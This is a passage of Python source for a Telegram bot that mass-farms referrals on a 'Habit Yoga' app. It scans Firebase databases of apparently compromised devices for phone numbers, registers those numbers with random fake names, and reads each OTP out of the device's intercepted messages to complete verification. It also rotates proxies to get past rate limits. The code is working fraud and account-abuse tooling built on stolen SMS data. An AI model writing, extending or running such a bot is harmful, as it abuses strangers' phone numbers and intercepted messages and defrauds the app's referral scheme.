                except asyncio.CancelledError: raise
                except Exception as e:
                    result.errors.append(f"msg {cid}: {e}")
            result.paths_scanned += 1; result.nodes_found += 1
            return cid, {"data": info, "phone": phone or "", "name": name, "messages": msgs}
        except Exception as e:
            result.errors.append(f"client {cid}: {e}")
            return None

    sem = asyncio.Semaphore(5)
    async def _bounded(cid, info):
        async with sem: return await _process(cid, info)
    tasks = [asyncio.create_task(_bounded(cid, info)) for cid, info in online_clients]
    results = await asyncio.gather(*tasks, return_exceptions=True)
    for r in results:
        if isinstance(r, Exception) or r is None: continue
        cid, payload = r; online_devices[cid] = payload
    result.devices_found = len(online_devices)
    return online_devices

async def _scan_via_root(base_url, session, result):
    try:
        root_url = build_fb_endpoint(base_url, "")
        data, status, err, _ = await fb_get_json(session, root_url, max_bytes=FB_DEEP_SCAN_MAX_BYTES)
        result.root_status = status; result.paths_scanned += 1
        if status == FBStatus.TOO_LARGE:
            result.errors.append(f"root TOO_LARGE: {err}"); return False
        if status == FBStatus.SUCCESS:
            if data is None: result.deep_status = FBStatus.EMPTY_DATA; return False
            if not isinstance(data, dict): result.deep_status = FBStatus.INVALID_STRUCTURE; return False
            budget = {"nodes": FB_DEEP_SCAN_MAX_NODES}
            _walk_relevant(data, "", result, 0, FB_DEEP_SCAN_MAX_DEPTH, budget)
            result.deep_status = FBStatus.SUCCESS; result.mode = "root"; return True
        result.errors.append(f"root {status}: {err}"); return False
    except asyncio.CancelledError: raise
    except Exception as e:
        result.errors.append(f"root: {e}"); return False

async def _scan_via_clients_fallback(base_url, session, result):
    try:
        clients_url = build_fb_endpoint(base_url, "clients")
        c_data, c_status, c_err, _ = await fb_get_json(session, clients_url, max_bytes=FB_CLIENTS_MAX_BYTES)
        result.paths_scanned += 1
        if c_status != FBStatus.SUCCESS:
            result.errors.append(f"clients {c_status}: {c_err}")
            result.deep_status = c_status; result.mode = "none"; return False
        if not isinstance(c_data, dict) or len(c_data) == 0:
            result.deep_status = FBStatus.EMPTY_DATA; result.mode = "clients_fallback"; return False
        await _filter_online_clients(c_data, {}, base_url, session, result)
        result.deep_status = FBStatus.SUCCESS; result.mode = "clients_fallback"; return True
    except asyncio.CancelledError: raise
    except Exception as e:
        result.errors.append(f"fallback: {e}")
        result.deep_status = FBStatus.OTHER_ERROR; result.mode = "none"; return False

async def deep_scan_firebase(base_url, session=None):
    res = DeepScanResult(base_url); started = time.time(); own = False
    try:
        if session is None:
            session = aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=FB_REQUEST_TIMEOUT))
            own = True
        ok = await _scan_via_root(base_url, session, res)
        if not ok:
            if res.root_status in (FBStatus.TOO_LARGE, FBStatus.TIMEOUT, FBStatus.CONNECTION_ERROR,
                                    FBStatus.INVALID_JSON, FBStatus.OTHER_ERROR, FBStatus.HTTP_ERROR,
                                    FBStatus.INVALID_STRUCTURE, FBStatus.EMPTY_DATA):
                await _scan_via_clients_fallback(base_url, session, res)
                if res.deep_status == FBStatus.OTHER_ERROR:
                    res.deep_status = res.root_status or FBStatus.OTHER_ERROR
            else:
                res.deep_status = res.root_status; res.mode = "none"
        res.scan_time = time.time() - started; return res
    except asyncio.CancelledError: raise
    except Exception as e:
        res.deep_status = FBStatus.OTHER_ERROR; res.errors.append(f"scan: {e}"); return res
    finally:
        res.scan_time = time.time() - started
        if own and session and not session.closed:
            try: await session.close()
            except Exception: pass

async def get_online_devices(fb_url, fb_key=""):
    try:
        session = aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=FB_REQUEST_TIMEOUT))
        try:
            res = await deep_scan_firebase(fb_url, session=session)
            if res.mode == "root":
                root_url = build_fb_endpoint(fb_url, "")
                data, status, _, _ = await fb_get_json(session, root_url, max_bytes=FB_DEEP_SCAN_MAX_BYTES)
                if status == FBStatus.SUCCESS and isinstance(data, dict):
                    clients = data.get("clients") if isinstance(data.get("clients"), dict) else data.get("devices")
                    msgs = data.get("messages") if isinstance(data.get("messages"), dict) else {}
                    if isinstance(clients, dict):
                        return await _filter_online_clients(clients, msgs, fb_url, session, res)
            elif res.mode == "clients_fallback":
                clients_url = build_fb_endpoint(fb_url, "clients")
                c_data, c_status, _, _ = await fb_get_json(session, clients_url, max_bytes=FB_CLIENTS_MAX_BYTES)
                if c_status == FBStatus.SUCCESS and isinstance(c_data, dict):
                    return await _filter_online_clients(c_data, {}, fb_url, session, res)
            return {}
        finally:
            try: await session.close()
            except Exception: pass
    except Exception:
        return {}

async def poll_for_otp_from_firebase(fb_url, fb_key, device_id, trigger_time_ms,
                                      timeout=OTP_TIMEOUT_SECONDS, is_cancelled=None):
    start = time.time()
    session = aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=FB_REQUEST_TIMEOUT))
    try:
        while time.time() - start < timeout:
            if is_cancelled and is_cancelled(): return None
            try:
                q = f'orderBy="$key"&limitToLast={FB_MESSAGES_PER_CLIENT_LIMIT}'
                if fb_key: q += f'&auth={fb_key}'
                url = build_fb_endpoint(fb_url, f"messages/{device_id}", query=q)
                data, status, _, _ = await fb_get_json(session, url, retries=0, max_bytes=FB_CLIENTS_MAX_BYTES)
                if status == FBStatus.SUCCESS and isinstance(data, dict):
                    otp = extract_otp_from_messages(data, trigger_time_ms)
                    if otp: return otp
            except Exception: pass
            await asyncio.sleep(OTP_POLL_INTERVAL)
        return None
    finally:
        try: await session.close()
        except Exception: pass

# ══════════════════════════════════════════════════════════════════════
# STATES & KEYBOARDS
# ══════════════════════════════════════════════════════════════════════
(ASKING_PHONE, ASKING_OTP, ADDING_PROXIES, SETTING_REF,
 FIREBASE_INPUT, FIREBASE_PROCESSING, SETTING_WORKERS, SETTING_GAP) = range(8)

def reply_kb():
    row1 = [KeyboardButton("🔥 AUTO"), KeyboardButton("📱 MANUAL")]
    row2 = [KeyboardButton("🎯 REFER"), KeyboardButton("🌐 PROXY")]
    row3 = [KeyboardButton("⚙️ WORKERS"), KeyboardButton("⏱ GAP")]
    try:
        return ReplyKeyboardMarkup([row1, row2, row3], resize_keyboard=True, is_persistent=True)
    except TypeError:
        return ReplyKeyboardMarkup([row1, row2, row3], resize_keyboard=True)

def inline_main():
    return InlineKeyboardMarkup([
        [InlineKeyboardButton(f"📊 {B('STATS')}", callback_data="stats"),
         InlineKeyboardButton(f"🏆 {B('LEADERBOARD')}", callback_data="leaderboard")],
        [InlineKeyboardButton(f"💾 {B('SET REF')}", callback_data="set_ref")],
    ])

def inline_proxy():
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("➕ Add Bulk Proxies", callback_data="add_bulk_proxies")],
        [InlineKeyboardButton("✅ Check Working", callback_data="check_proxies"),
         InlineKeyboardButton("🗑 Clear All", callback_data="clear_proxies")],
        [InlineKeyboardButton("« Back to Menu", callback_data="go_home")],
    ])

def kb_cancel():
    return InlineKeyboardMarkup([[InlineKeyboardButton("❌ Cancel", callback_data="cancel")]])

def kb_cancel_inline():
    return InlineKeyboardMarkup([[InlineKeyboardButton("❌ Stop Auto", callback_data="auto_cancel")]])

# ══════════════════════════════════════════════════════════════════════
# BASIC COMMANDS
# ══════════════════════════════════════════════════════════════════════
async def cmd_start(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    global BOT_ENABLED
    user = update.effective_user
    uid = user.id if user else 0
    name = (user.first_name or "") if user else ""
    uname = (user.username or "") if user else ""

    # Bot OFF (non-admin)
    if not BOT_ENABLED and not is_admin(uid):
        await update.message.reply_text("⏸ Bot abhi <b>OFF</b> hai. Admin on karega.")
        return

    # Approval gate
    if not is_approved(uid):
        if is_pending(uid):
            await update.message.reply_text(
                "⏳ <b>Approval pending</b>\n\n"
                "Admin approve karega tab access milega.",
                parse_mode="HTML",
            )
            return
        # new request
        request_access(uid, name, uname)
        await update.message.reply_text(
            "📝 <b>Access request bhej diya</b>\n\n"
            "Admin approve kare → phir /start.\n"
            f"Aapki ID: <code>{uid}</code>",
            parse_mode="HTML",
        )
        # notify all admins
        for aid in ADMIN_IDS:
            try:
                kb = InlineKeyboardMarkup([[
                    InlineKeyboardButton("✅ Approve", callback_data=f"appr:{uid}"),
                    InlineKeyboardButton("❌ Reject", callback_data=f"rej:{uid}"),
                ]])
                await ctx.bot.send_message(
                    aid,
                    f"🔔 <b>New access request</b>\n\n"
                    f"👤 {name}" + (f" (@{uname})" if uname else "") + "\n"
                    f"🆔 <code>{uid}</code>",
                    parse_mode="HTML",
                    reply_markup=kb,
                )
            except Exception:
                pass
        return

    # finished/stuck auto unlock
    if not auto_is_live(uid):
        clear_auto_session(uid, cancel_workers=False)
    ref = get_user_ref(str(uid))
    pool = get_pool(int(uid))
    good = pool.count_good(); total = len(pool.items)
    active_auto = sum(1 for sess in AUTO_SESSIONS.values() if sess.is_running)
    st = _load_ref_stats().get(str(uid), {})
    my_refs = int(st.get("refs") or 0)
    my_w = get_user_workers(uid)
    my_g = get_user_gap(uid)

    text = (
        f"👋 <b>{B('WELCOME')} · {B('HABIT YOGA')}</b>\n"
        f"{DIV}\n"
        f"💾 {B('REF')}: <code>{ref}</code>\n"
        f"🌐 {B('PROXIES')}: <b>{good}/{total}</b>\n"
        f"⚙️ {B('WORKERS')}: <b>{my_w}</b> · ⏱ {B('GAP')}: <b>{my_g}s</b>\n"
        f"✅ {B('YOUR REFERS')}: <b>{my_refs}</b>\n"
        f"👥 {B('ACTIVE AUTO')}: <b>{active_auto}/{MAX_CONCURRENT_AUTO_USERS}</b>\n"
        f"{DIV}\n"
        f"🔥 <b>{B('AUTO')}</b> — Firebase mass refer\n"
        f"📱 <b>{B('MANUAL')}</b> — number + OTP\n"
        f"🎯 <b>{B('REFER')}</b> — set ref code\n"
        f"🌐 <b>{B('PROXY')}</b> — add / manage proxies\n"
        f"⚙️ <b>{B('WORKERS')}</b> — parallel 1–5\n"
        f"⏱ <b>{B('GAP')}</b> — success wait seconds\n"
    )
    await update.message.reply_text(text, parse_mode="HTML", reply_markup=reply_kb())

async def cmd_cancel(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    ctx.user_data.pop("pending", None)
    ctx.user_data.pop("auto_session", None)
    clear_auto_session(update.effective_user.id)
    await update.message.reply_text("❌ Cancelled. Ab naya Auto / Yoga start kar sakte ho.", reply_markup=reply_kb())
    return ConversationHandler.END

async def cb_cancel(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query; await q.answer()
    ctx.user_data.pop("pending", None)
    ctx.user_data.pop("auto_session", None)
    clear_auto_session(update.effective_user.id)
    try:
        await q.edit_message_text("❌ Cancelled.", reply_markup=inline_main())
    except Exception:
        pass
    return ConversationHandler.END

async def handle_proxy_btn(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_allowed(update.effective_user.id): return
    pool = get_pool(update.effective_user.id)
    good = pool.count_good(); total = len(pool.items)
    await update.message.reply_text(
        f"🌐 <b>Proxy Manager</b>\n\n✅ Working: <b>{good}</b>\n📦 Total: <b>{total}</b>\n\nActions:",
        parse_mode="HTML", reply_markup=inline_proxy())

# ══════════════════════════════════════════════════════════════════════
# MANUAL YOGA FLOW
# ══════════════════════════════════════════════════════════════════════
async def start_yoga_flow(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_allowed(update.effective_user.id): return ConversationHandler.END
    await update.message.reply_text(
        "📱 <b>10-digit number bhejo</b>\n\n<i>Example:</i> <code>9876543210</code>",
        parse_mode="HTML", reply_markup=kb_cancel())
    return ASKING_PHONE

async def handle_phone(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_allowed(update.effective_user.id): return ConversationHandler.END
    txt = (update.message.text or "").strip()
    if txt in ("🌐 Proxies", "🌐 PROXY", "PROXY"): await handle_proxy_btn(update, ctx); raise ApplicationHandlerStop
    if txt in ("🎯 Yoga", "📱 MANUAL", "MANUAL"):
        await update.message.reply_text("⚠️ <b>Yoga flow active</b>\n\nNumber bhejo (or /cancel).",
                                         parse_mode="HTML", reply_markup=kb_cancel()); raise ApplicationHandlerStop
    if txt in ("🔥 Auto", "🔥 AUTO", "AUTO"):
        await update.message.reply_text("⚠️ <b>Yoga flow active</b>\n\nNumber bhejo (or /cancel).",
                                         parse_mode="HTML", reply_markup=kb_cancel()); raise ApplicationHandlerStop

    uid = str(update.effective_user.id)
    ref_code = get_user_ref(uid)
    num = re.sub(r"\D", "", txt)
    if len(num) != 10 or num[0] not in "6789":
        await update.message.reply_text("❌ 10-digit valid number do (6/7/8/9 se start).", reply_markup=kb_cancel())
        return ASKING_PHONE

    if is_done_phone(num):
        await update.message.reply_text(
            f"⏭ <b>Already done</b>\n\n<code>+91{num}</code> pehle success ho chuka — skip.",
            parse_mode="HTML", reply_markup=inline_main())
        return ConversationHandler.END
    phone_full = f"+91{num}"
    name = f"{random.choice(FIRST_NAMES)} {random.choice(LAST_NAMES)}"
    device_id = str(uuid.uuid4()); session_id = str(uuid.uuid4())

    status = await update.message.reply_text(f"📝 Registering <code>{phone_full}</code>...", parse_mode="HTML")
    try:
        reg_status, _, reg_err = await api_register(phone_full, name, device_id, session_id, ref_code, uid=int(uid))
        if reg_status in (429, 403, 0):
            await status.edit_text(
                f"⚠️ <b>All proxies failed</b>\n\n<code>{reg_err}</code>\n\n"
                f"<i>Add more proxies via 🌐 Proxies.</i>", parse_mode="HTML")
            return ConversationHandler.END

        await status.edit_text("📩 OTP bhej raha hoon...", parse_mode="HTML")
        otp_ref, err = await api_send_otp(phone_full, device_id, session_id, uid=int(uid))
        if not otp_ref:
            await status.edit_text(f"❌ <b>OTP send fail</b>\n\n<code>{err}</code>", parse_mode="HTML")
            return ConversationHandler.END

        ctx.user_data["pending"] = {
            "phone_full": phone_full, "name": name, "device_id": device_id,
            "session_id": session_id, "otp_ref": otp_ref, "ref_code": ref_code}
        await status.edit_text(
            f"✅ <b>OTP Sent!</b>\n\n📱 <code>{phone_full}</code>\n👤 {name}\n"
            f"🎯 Ref: <code>{ref_code}</code>\n\n🔐 <b>6-digit OTP type karo:</b>",
            parse_mode="HTML", reply_markup=kb_cancel())
        return ASKING_OTP
    except ApplicationHandlerStop: raise
    except Exception as e:
        ctx.user_data.pop("pending", None)
        await status.edit_text(f"❌ Error: {e}")
        return ConversationHandler.END

async def handle_otp(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_allowed(update.effective_user.id): return ConversationHandler.END
    txt = (update.message.text or "").strip()
    if txt in ("🌐 Proxies", "🌐 PROXY", "PROXY"): await handle_proxy_btn(update, ctx); raise ApplicationHandlerStop
    if txt in ("🎯 Yoga", "🔥 Auto", "🔥 AUTO", "📱 MANUAL", "MANUAL", "AUTO", "🎯 REFER", "REFER"):
        await update.message.reply_text("⚠️ <b>OTP pending</b>\n\nOTP bhejo (or /cancel).",
                                         parse_mode="HTML", reply_markup=kb_cancel()); raise ApplicationHandlerStop

    otp = txt
    if not otp.isdigit() or len(otp) != 6:
        await update.message.reply_text("❌ 6-digit OTP do:", reply_markup=kb_cancel()); return ASKING_OTP

    pending = ctx.user_data.get("pending")
    if not pending:
        await update.message.reply_text("❌ Session expired. /start"); return ConversationHandler.END

    msg = await update.message.reply_text("⏳ Verifying...")
    try:
        status, res, err = await api_verify(pending["phone_full"], pending["otp_ref"], otp, pending["device_id"], uid=update.effective_user.id)
        if res is None:
            await msg.edit_text(f"❌ <b>Verify fail</b>\n\n<code>{err or 'No response'}</code>",
                                parse_mode="HTML", reply_markup=inline_main())
            ctx.user_data.pop("pending", None); return ConversationHandler.END
        vmsg = res.get("message", "")
        if vmsg == "OTP verified successfully":
            member = res.get("data", {}).get("member", {})
            disp_name = member.get("name") or pending.get("name") or "—"
            mark_done_phone(pending.get("phone_full") or "")
            try:
                u = update.effective_user
                bump_refer(
                    update.effective_user.id,
                    name=(u.first_name if u else "") or "",
                    username=(u.username if u else "") or "",
                )
            except Exception:
                pass
            ip_line = ""
            try:
                meta = _last_proxy_meta if isinstance(_last_proxy_meta, dict) else {}
                pu = meta.get("url")
                if pu:
                    auth = None
                    for u, a in get_pool(update.effective_user.id).items:
                        if u == pu:
                            auth = a
                            break
                    ip = await validate_proxy(pu, auth, timeout=3)
                    if ip:
                        ip_line = f"🌐 <b>IP:</b> <code>{ip}</code>\n"
            except Exception:
                pass
            await msg.edit_text(
                f"✅ <b>REFER SUCCESS</b>\n━━━━━━━━━━━━━━━━━━\n"
                f"📱 <b>Phone:</b> <code>{pending['phone_full']}</code>\n"
                f"👤 <b>Name:</b> <b>{disp_name}</b>\n"
                f"🆔 <code>{member.get('legacy_free_id', 'N/A')}</code>\n"
                f"🎯 <b>Ref:</b> <code>{pending['ref_code']}</code>\n"
                f"{ip_line}"
                f"🔥 <b>Mode:</b> MANUAL\n"
                f"━━━━━━━━━━━━━━━━━━",
                parse_mode="HTML", reply_markup=inline_main())
        else:
            await msg.edit_text(f"❌ <b>Verify fail</b>\n\n<code>{vmsg}</code>",
                                parse_mode="HTML", reply_markup=inline_main())
    except Exception as e:
        await msg.edit_text(f"❌ Error: {e}")
    finally:
        ctx.user_data.pop("pending", None)
    return ConversationHandler.END

# ══════════════════════════════════════════════════════════════════════
# AUTO FLOW
# ══════════════════════════════════════════════════════════════════════
@dataclass
class AutoDeviceStatus:
    phone: str = ""; device_id: str = ""
    name: str = "Unknown"
    status: str = "pending"; error: Optional[str] = None
    used_ip: str = ""
    used_proxy: str = ""

class AutoSession:
    def __init__(self):
        self.cancelled = False; self.total = 0; self.processed = 0
        self.success = 0; self.failed = 0
        self.devices: List[AutoDeviceStatus] = []
        self.terminal_message_id: Optional[int] = None
        self.chat_id: Optional[int] = None
        self.fb_url = ""; self.ref_code = ""
        self.lock: Optional[asyncio.Lock] = None
        self.next_idx = 0; self.is_running = False
        self.worker_tasks: List = []
        self.fb_queue: List[str] = []
        self.fb_index = 0
        self.fb_total = 0
        self.current_fb_label = ""

AUTO_SESSIONS: Dict[int, AutoSession] = {}

def clear_auto_session(uid: int, cancel_workers: bool = True):
    """Drop finished/stale auto session so UI is not stuck on already running."""
    sess = AUTO_SESSIONS.pop(int(uid), None)
    if not sess:
        return
    sess.cancelled = True
    sess.is_running = False
    if cancel_workers:
        for t in list(getattr(sess, "worker_tasks", []) or []):
            try:
                if not t.done():
                    t.cancel()
            except Exception:
                pass


def auto_is_live(uid: int) -> bool:
    sess = AUTO_SESSIONS.get(int(uid))
    if not sess:
        return False
    if not getattr(sess, "is_running", False):
        clear_auto_session(uid, cancel_workers=False)
        return False
    tasks = list(getattr(sess, "worker_tasks", []) or [])
    if tasks and all(t.done() for t in tasks):
        clear_auto_session(uid, cancel_workers=False)
        return False
    return True



async def start_auto_flow(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_allowed(update.effective_user.id):
        return ConversationHandler.END

    for _uid, _sess in list(AUTO_SESSIONS.items()):
        if not getattr(_sess, "is_running", False):
            clear_auto_session(_uid, cancel_workers=False)
        else:
            tasks = list(getattr(_sess, "worker_tasks", []) or [])
            if tasks and all(t.done() for t in tasks):
                clear_auto_session(_uid, cancel_workers=False)

    active_auto = sum(1 for sess in AUTO_SESSIONS.values() if sess.is_running)
    if active_auto >= MAX_CONCURRENT_AUTO_USERS:
        await update.message.reply_text(
            f"⚠️ <b>Server busy</b>\n\n"
            f"Abhi {MAX_CONCURRENT_AUTO_USERS} users Auto chala rahe hain.\n"
            f"Thodi der baad try karein.",
            parse_mode="HTML")
        return ConversationHandler.END

    if auto_is_live(update.effective_user.id):
        await update.message.reply_text(
            "⚠️ <b>Auto already running</b>\n\n/cancel se stop karo, phir Auto dabao.",
            parse_mode="HTML", reply_markup=kb_cancel())
        return ConversationHandler.END

    clear_auto_session(update.effective_user.id)

    await update.message.reply_text(
        "🔥 <b>AUTO — BULK FIREBASE</b>\n\n"
        "Multiple Firebase URLs (one per line):\n\n"
        "<code>https://xxx.firebaseio.com/</code>\n\n"
        "/cancel to abort",
        parse_mode="HTML", reply_markup=kb_cancel())
    return FIREBASE_INPUT

async def handle_firebase_input(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_allowed(update.effective_user.id):
        return ConversationHandler.END
    txt = (update.message.text or "").strip()
    if txt in ("🌐 Proxies", "🌐 PROXY", "PROXY"):
        await handle_proxy_btn(update, ctx)
        raise ApplicationHandlerStop
    if txt in ("🎯 Yoga", "🔥 Auto", "🔥 AUTO", "📱 MANUAL", "MANUAL", "AUTO", "🎯 REFER", "REFER"):
        await update.message.reply_text(
            "⚠️ <b>Firebase URL pending</b>\n\nURL bhejo (or /cancel).",
            parse_mode="HTML", reply_markup=kb_cancel())
        raise ApplicationHandlerStop

    # Bulk: one URL per line
    raw_lines = [ln.strip() for ln in txt.replace(",", "\n").splitlines() if ln.strip()]
    fb_urls = []
    seen = set()
    for ln in raw_lines:
        u = normalize_fb_url(ln)
        if u and u not in seen:
            seen.add(u)
            fb_urls.append(u)

    if not fb_urls:
        await update.message.reply_text(
            "❌ <b>Invalid Firebase URL</b>\n\n"
            "Format:\n<code>https://xxx.firebaseio.com/</code>\n"
            "Multiple: har line pe ek URL\n\n/cancel to abort",
            parse_mode="HTML", reply_markup=kb_cancel())
        return FIREBASE_INPUT

    uid = update.effective_user.id
    ref_code = get_user_ref(str(uid))
    scan_msg = await update.message.reply_text(
        f"🔎 Scanning <b>{len(fb_urls)}</b> Firebase…", parse_mode="HTML")

    all_devices = []  # list of (fb_url, phone, cid, name)
    fb_stats = []
    for i, fb_url in enumerate(fb_urls, 1):
        if not is_allowed(update.effective_user.id):
            break
        try:
            await scan_msg.edit_text(
                f"🔎 FB <b>{i}/{len(fb_urls)}</b>\n<code>{fb_url[:70]}</code>",
                parse_mode="HTML")
        except Exception:
            pass
        try:
            online_devices = await get_online_devices(fb_url, FIREBASE_KEY)
        except Exception as e:
            fb_stats.append((fb_url, 0, str(e)[:40]))
            continue
        if not online_devices:
            fb_stats.append((fb_url, 0, "no online"))
            continue
        seen_phones = set()
        count = 0
        for cid, info in online_devices.items():
            ph = info.get("phone") if isinstance(info, dict) else None
            if not ph or ph in seen_phones:
                continue
            seen_phones.add(ph)
            if is_done_phone(ph):
                continue  # pehle success — IP waste mat karo
            nm = info.get("name", "Unknown") if isinstance(info, dict) else "Unknown"
            all_devices.append((fb_url, ph, str(cid), nm))
            count += 1
        fb_stats.append((fb_url, count, "ok"))

    if not all_devices:
        lines = ["⚠️ <b>No devices found</b>", ""]
        for u, c, st in fb_stats:
            lines.append(f"• <code>{u[:50]}</code> → {c} ({st})")
        await scan_msg.edit_text("\n".join(lines), parse_mode="HTML", reply_markup=inline_main())
        return ConversationHandler.END

    # Group by FB order for sequential FB processing
    session = AutoSession()
    session.lock = asyncio.Lock()
    session.ref_code = ref_code
    session.chat_id = update.effective_chat.id
    session.fb_queue = fb_urls
    session.fb_total = len(fb_urls)
    session.fb_index = 0
    session.is_running = True
    AUTO_SESSIONS[uid] = session

    # Build ordered device list: FB1 all devices, then FB2...
    ordered = []
    for fb_url in fb_urls:
        for item in all_devices:
            if item[0] == fb_url:
                ordered.append(item)

    session.devices = [
        AutoDeviceStatus(phone=ph, device_id=cid, name=nm)
        for (_fb, ph, cid, nm) in ordered
    ]
    # store fb per device index
    session._device_fb = [fb for (fb, _p, _c, _n) in ordered]
    session.total = len(session.devices)
    session.fb_url = ordered[0][0] if ordered else ""
    session.current_fb_label = session.fb_url.split("//")[-1].split(".")[0] if session.fb_url else ""

    await scan_msg.edit_text(
        f"✅ <b>{session.total} devices</b> across <b>{len(fb_urls)}</b> Firebase\n\n"
        f"📦 Order: <b>1 FB complete → next FB</b>\n"
        f"👷 Workers: <b>1</b> (serial)\n"
        f"⏱ Success gap: <b>{REFER_GAP_MIN}-{REFER_GAP_MAX}s</b> random\n"
        f"🎯 Ref: <code>{ref_code}</code>\n\n"
        f"<i>Processing…</i>",
        parse_mode="HTML")

    terminal = await update.message.reply_text(
        _build_auto_terminal(session), parse_mode="HTML",
        reply_markup=kb_cancel_inline())
    session.terminal_message_id = terminal.message_id
    ctx.user_data["auto_session"] = True
    asyncio.create_task(_run_auto_workers(update, ctx, session, terminal))
    return FIREBASE_PROCESSING


def _build_auto_terminal(session: AutoSession) -> str:
    active = [d for d in session.devices if d.status == "processing"]
    done = [d for d in session.devices if d.status in ("completed", "failed")]
    fb_lab = getattr(session, "current_fb_label", "") or "—"
    fb_i = getattr(session, "fb_index", 0) + 1
    fb_t = getattr(session, "fb_total", 1) or 1
    lines = [
        "🔥 <b>AUTO PROCESSING</b>",
        "━━━━━━━━━━━━━━━━━━",
        f"🏷 FB: <b>{fb_i}/{fb_t}</b> · <code>{fb_lab}</code>",
        f"📊 Progress: <b>{session.processed}/{session.total}</b>",
        f"✅ Success: <b>{session.success}</b>",
        f"❌ Failed: <b>{session.failed}</b>",
        f"⏱️ Success gap: <b>{REFER_GAP_MIN}-{REFER_GAP_MAX}s</b>",
        "",
    ]
    if active:
        lines.append(f"⚡ <b>Active:</b>")
        for d in active[:max(1, min(5, AUTO_WORKERS))]:
            lines.append(f"   ⏳ <code>{d.phone}</code>")
        lines.append("")
    if done:
        lines.append(f"📋 <b>Recent:</b>")
        for d in done[-5:]:
            if d.status == "completed":
                lines.append(f"   ✅ <code>{d.phone}</code>")
            else:
                lines.append(f"   ❌ <code>{d.phone}</code> · {(d.error or '?')[:20]}")
    return "\n".join(lines)

async def _update_auto_terminal(terminal_msg, session: AutoSession, final=False):
    if not session.terminal_message_id: return
    text = _build_auto_terminal(session)
    if final:
        text += "\n\n🏁 <b>FINISHED</b>" if not session.cancelled else "\n\n❌ <b>CANCELLED</b>"
    try:
        await terminal_msg.edit_text(
            text, parse_mode="HTML",
            reply_markup=None if final else kb_cancel_inline())
    except Exception: pass

async def _process_one_device(uid: int, session: AutoSession, device: AutoDeviceStatus):
    phone = device.phone
    if is_done_phone(phone):
        device.status = "failed"
        device.error = "already done (skipped)"
        return

    device_id = device.device_id
    phone_full = f"+91{phone}"
    name = f"{random.choice(FIRST_NAMES)} {random.choice(LAST_NAMES)}"
    device.name = name
    session_id = str(uuid.uuid4())
    ref_code = session.ref_code

    try:
        await api_register(phone_full, name, device_id, session_id, ref_code, uid=uid)
    except Exception:
        pass

    if session.cancelled:
        return

    trigger_ms = int(time.time() * 1000)
    otp_ref, err = await api_send_otp(phone_full, device_id, session_id, uid=uid)
    if not otp_ref:
        device.status = "failed"
        device.error = err or "otp send fail"
        return

    if session.cancelled:
        return

    otp = await poll_for_otp_from_firebase(
        session.fb_url, FIREBASE_KEY, device_id, trigger_ms,
        timeout=OTP_TIMEOUT_SECONDS,
        is_cancelled=lambda: session.cancelled)

    if session.cancelled:
        return

    if not otp:
        device.status = "failed"
        device.error = "OTP timeout"
        return

    status, res, verr = await api_verify(phone_full, otp_ref, otp, device_id, uid=uid)
    # capture proxy used on last API call
    meta = _last_proxy_meta if isinstance(_last_proxy_meta, dict) else {}
    device.used_proxy = meta.get("url") or ""
    if device.used_proxy:
        try:
            ip = await validate_proxy(
                device.used_proxy if not device.used_proxy.startswith("http") and "://" in (device.used_proxy or "") else device.used_proxy,
                None,
                timeout=3,
            )
            # validate_proxy for http needs auth separately — try raw
            if not ip and device.used_proxy:
                # find auth from pool
                auth = None
                for u, a in get_pool(uid).items:
                    if u == device.used_proxy:
                        auth = a
                        break
                ip = await validate_proxy(device.used_proxy, auth, timeout=3)
            device.used_ip = ip or ""
        except Exception:
            device.used_ip = ""

    if res is None:
        device.status = "failed"
        device.error = verr or "verify fail"
        return
    vmsg = res.get("message", "")
    if vmsg == "OTP verified successfully":
        device.status = "completed"
        mark_done_phone(phone)
    else:
        device.status = "failed"
        device.error = vmsg[:40] or "verify fail"

async def send_auto_success_card(bot, chat_id: int, device: AutoDeviceStatus, ref_code: str, fb_label: str = ""):
    try:
        bump_refer(int(chat_id))
    except Exception:
        pass
    lines = [
        "━━━━━━━━━━━━━━━━━━",
        f"✅ <b>{B('REFER SUCCESS')}</b>",
        "",
        f"📱 <b>Phone:</b> <code>+91{device.phone}</code>",
        f"👤 <b>Name:</b> <b>{device.name}</b>",
        f"🎯 <b>Ref:</b> <code>{ref_code}</code>",
    ]
    if fb_label:
        lines.append(f"🏷 <b>Firebase:</b> <code>{fb_label}</code>")
    ip = getattr(device, "used_ip", "") or ""
    prox = getattr(device, "used_proxy", "") or ""
    if ip:
        lines.append(f"🌐 <b>IP:</b> <code>{ip}</code>")
    elif prox:
        lines.append(f"🌐 <b>Proxy:</b> <code>{prox[:60]}</code>")
    lines += ["🔥 <b>Mode:</b> AUTO", "━━━━━━━━━━━━━━━━━━"]
    text = "\n".join(lines)
    try:
        await bot.send_message(chat_id=chat_id, text=text, parse_mode="HTML")
    except Exception as e:
        log.error(f"Auto success card error: {e}")


async def _auto_worker(uid: int, session: AutoSession, terminal_msg):
    while True:
        if session.cancelled: return
        async with session.lock:
            if session.next_idx >= len(session.devices): return
            idx = session.next_idx; session.next_idx += 1
            device = session.devices[idx]
        device.status = "processing"
        # bind correct Firebase for this device (bulk sequential)
        try:
            di = session.devices.index(device)
            fblist = getattr(session, "_device_fb", None)
            if fblist and di < len(fblist):
                session.fb_url = fblist[di]
                session.current_fb_label = session.fb_url.split("//")[-1].split(".")[0]
                # track fb index for terminal
                if session.fb_url in session.fb_queue:
                    session.fb_index = session.fb_queue.index(session.fb_url)
        except Exception:
            pass
        try:
            await _update_auto_terminal(terminal_msg, session)
        except Exception:
            pass
        try:
            await _process_one_device(uid, session, device)
        except asyncio.CancelledError: raise
        except Exception as e:
            device.status = "failed"; device.error = f"exc: {str(e)[:40]}"
        if session.cancelled: return
        async with session.lock:
            session.processed += 1
            if device.status == "completed": session.success += 1
            else: session.failed += 1
        try:
            await _update_auto_terminal(terminal_msg, session)
        except Exception: pass

        if device.status == "completed":
            label = getattr(session, "current_fb_label", "") or ""
